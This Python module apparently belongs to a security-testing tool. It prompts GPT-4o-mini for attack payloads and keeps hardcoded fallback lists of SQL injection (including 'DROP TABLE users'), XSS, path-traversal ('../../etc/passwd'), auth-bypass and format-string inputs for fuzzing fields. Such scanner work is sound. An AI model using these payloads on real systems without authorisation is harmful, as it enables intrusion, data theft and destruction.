"""
ai_engine/payload_generator.py

Phase 3: GenAI-powered attack payload generator using OpenAI GPT-4o-mini.

Generates categorized security payloads:
- SQL Injection (classic, blind, time-based, UNION)
- XSS (stored, reflected, DOM-based)
- IDOR (sequential enumeration, path traversal)
- Buffer Overflow (extreme lengths)
- Auth Bypass (SQL injection variants)

Uses caching to avoid repeated API calls (saves cost).
"""

import os
import json
from typing import List
from utils.logger import get_logger
from utils.config_loader import get_config, get_env

logger = get_logger(__name__)


class PayloadGenerator:
    """
    GenAI-powered payload generator.

    Usage:
        gen = PayloadGenerator()
        payloads = gen.generate("SQL_INJECTION", field_type="email", count=20)
        # Returns: ["' OR '1'='1", "admin'--", ...]
    """

    def __init__(self):
        self.config = get_config()
        self.cache_dir = self.config["ai_engine"]["cache_path"]
        os.makedirs(self.cache_dir, exist_ok=True)

        # Check if OpenAI is available
        self.api_key = get_env("OPENAI_API_KEY")
        if not self.api_key:
            logger.warning("OPENAI_API_KEY not set. AI payload generation will fail.")
            self.client = None
        else:
            try:
                from openai import OpenAI

                self.client = OpenAI(api_key=self.api_key)
                logger.info("OpenAI client initialized")
            except ImportError:
                logger.error("openai package not installed. Run: pip install openai")
                self.client = None

    def generate(self, category: str, field_type: str = "text", count: int = 20, use_cache: bool = True) -> List[str]:
        """
        Generate attack payloads for a specific vulnerability category.

        Args:
            category: SQL_INJECTION, XSS, IDOR, BUFFER_OVERFLOW, AUTH_BYPASS
            field_type: email, text, number, url (helps GPT contextualize)
            count: number of payloads to generate
            use_cache: if True, returns cached payloads if available

        Returns:
            List of payload strings
        """
        cache_key = f"{category}_{field_type}_{count}"
        cache_file = os.path.join(self.cache_dir, f"{cache_key}.json")

        # Return cached if available
        if use_cache and os.path.exists(cache_file):
            with open(cache_file, "r") as f:
                cached = json.load(f)
                logger.info(f"Loaded {len(cached)} cached {category} payloads")
                return cached

        # Generate fresh payloads
        if not self.client:
            logger.error("OpenAI client not available. Cannot generate payloads.")
            return self._get_fallback_payloads(category, count)

        logger.info(f"Generating {count} {category} payloads via GPT-4o-mini...")

        prompt = self._build_prompt(category, field_type, count)

        try:
            response = self.client.chat.completions.create(
                model=self.config["ai_engine"]["model"],
                messages=[{"role": "user", "content": prompt}],
                response_format={"type": "json_object"},
                max_tokens=self.config["ai_engine"]["max_tokens"],
            )

            result = json.loads(response.choices[0].message.content)
            payloads = result.get("payloads", [])

            if not payloads:
                logger.warning("GPT returned empty payloads. Using fallback.")
                payloads = self._get_fallback_payloads(category, count)

            # Cache the result
            with open(cache_file, "w") as f:
                json.dump(payloads, f, indent=2)

            logger.info(f"Generated and cached {len(payloads)} {category} payloads")
            return payloads

        except Exception as e:
            logger.error(f"OpenAI API error: {e}")
            return self._get_fallback_payloads(category, count)

    def _build_prompt(self, category: str, field_type: str, count: int) -> str:
        """Build the GPT prompt for payload generation."""
        prompts = {
            "SQL_INJECTION": f"""You are a security testing expert. Generate {count} SQL injection payloads for testing a {field_type} input field.  # noqa: E501

Include variations:
- Classic: ' OR '1'='1, admin'--
- Blind: ' AND 1=1--, ' AND 1=2--
- Time-based: '; WAITFOR DELAY '00:00:05'--
- UNION: ' UNION SELECT NULL--
- Error-based: ' AND 1=CONVERT(int, (SELECT @@version))--

Return ONLY a JSON object:
{{"payloads": ["payload1", "payload2", ...]}}

No markdown, no explanation. Just the JSON.""",
            "XSS": f"""Generate {count} XSS (Cross-Site Scripting) payloads for a {field_type} field.

Include:
- Basic: <script>alert('xss')</script>
- Encoded: <img src=x onerror=alert('xss')>
- Event handlers: <body onload=alert('xss')>
- SVG-based: <svg onload=alert('xss')>
- JavaScript protocol: javascript:alert('xss')

Return ONLY JSON:
{{"payloads": ["payload1", "payload2", ...]}}""",
            "IDOR": f"""Generate {count} IDOR (Insecure Direct Object Reference) test values for an account_id parameter.  # noqa: E501

Include:
- Sequential: 1000, 1001, 1002, 9999
- Negative: -1, -999
- Zero and boundaries: 0, 999999999
- Path traversal attempts: ../admin, ../../etc/passwd
- SQL injection in path: ' OR 1=1--

Return ONLY JSON:
{{"payloads": ["payload1", "payload2", ...]}}""",
            "BUFFER_OVERFLOW": f"""Generate {count} buffer overflow test payloads for a {field_type} field.

Include strings of varying extreme lengths:
- 5000 characters
- 10000 characters
- 50000 characters
- Repeated patterns: AAAAA..., %s%s%s...
- Format string attacks: %x%x%x%x%n

Return ONLY JSON:
{{"payloads": ["payload1", "payload2", ...]}}""",
            "AUTH_BYPASS": f"""Generate {count} authentication bypass payloads for an email/username field.

Include:
- SQL injection: ' OR '1'='1'--, admin'--
- Empty: '', null
- Wildcards: %, *, admin%
- Boolean bypasses: true, 1=1
- Special chars: '; DROP TABLE users--

Return ONLY JSON:
{{"payloads": ["payload1", "payload2", ...]}}""",
        }

        return prompts.get(category, prompts["SQL_INJECTION"])

    def _get_fallback_payloads(self, category: str, count: int) -> List[str]:
        """Hardcoded fallback payloads when OpenAI is unavailable."""
        fallbacks = {
            "SQL_INJECTION": [
                "' OR '1'='1",
                "' OR '1'='1'--",
                "admin'--",
                "' OR 1=1--",
                "'; DROP TABLE users--",
                "' UNION SELECT NULL--",
                "1' AND '1'='1",
                "1' AND '1'='2",
                "' OR 'a'='a",
                "' UNION SELECT @@version--",
                "1'; WAITFOR DELAY '00:00:05'--",
                "admin' OR '1'='1'--",
                "' OR ''='",
                "1 OR 1=1",
                "' OR 'x'='x",
                "1' ORDER BY 1--",
                "1' ORDER BY 10--",
                "' AND 1=CONVERT(int, @@version)--",
                "' UNION ALL SELECT NULL--",
                "admin' #",
            ],
            "XSS": [
                "<script>alert('xss')</script>",
                "<img src=x onerror=alert('xss')>",
                "<svg onload=alert('xss')>",
                "javascript:alert('xss')",
                "<body onload=alert('xss')>",
                "<iframe src=javascript:alert('xss')>",
                "<input onfocus=alert('xss') autofocus>",
                "<select onfocus=alert('xss') autofocus>",
                "<marquee onstart=alert('xss')>",
                "<div onmouseover=alert('xss')>",
                "<img src=/ onerror=alert('xss')>",
                "'\"><script>alert(String.fromCharCode(88,83,83))</script>",
                "<script>alert(document.cookie)</script>",
                "<img src=x:alert('xss')>",
                "<svg><script>alert('xss')</script></svg>",
            ],
            "IDOR": [
                "1000",
                "1001",
                "1002",
                "9999",
                "0",
                "-1",
                "-999",
                "999999",
                "../admin",
                "../../etc/passwd",
                "' OR 1=1--",
                "admin",
                "root",
                "1 OR 1=1",
                "%",
                "*",
                "null",
                "ACC0002",
                "ACC0003",
                "ACC9999",
            ],
            "BUFFER_OVERFLOW": [
                "A" * 5000,
                "B" * 10000,
                "C" * 50000,
                "%s" * 1000,
                "%x" * 1000,
                "%n" * 100,
                "\x00" * 1000,
                "\xff" * 1000,
            ],
            "AUTH_BYPASS": [
                "' OR '1'='1'--",
                "admin'--",
                "' OR 1=1--",
                "admin' OR '1'='1",
                "",
                "null",
                "%",
                "*",
                "true",
                "1=1",
                "'; DROP TABLE users--",
            ],
        }

        base = fallbacks.get(category, fallbacks["SQL_INJECTION"])
        return (base * ((count // len(base)) + 1))[:count]


#
# CLI entry point for testing
#
if __name__ == "__main__":
    import argparse

    parser = argparse.ArgumentParser(description="Generate AI-powered attack payloads")
    parser.add_argument("category", choices=["SQL_INJECTION", "XSS", "IDOR", "BUFFER_OVERFLOW", "AUTH_BYPASS"])
    parser.add_argument("--count", type=int, default=20, help="Number of payloads")
    parser.add_argument("--no-cache", action="store_true", help="Force regenerate even if cached")
    args = parser.parse_args()

    gen = PayloadGenerator()
    payloads = gen.generate(args.category, count=args.count, use_cache=not args.no_cache)

    print(f"\n{args.category} Payloads ({len(payloads)}):")
    print("-" * 60)
    for i, p in enumerate(payloads, 1):
        print(f"{i:2}. {p}")
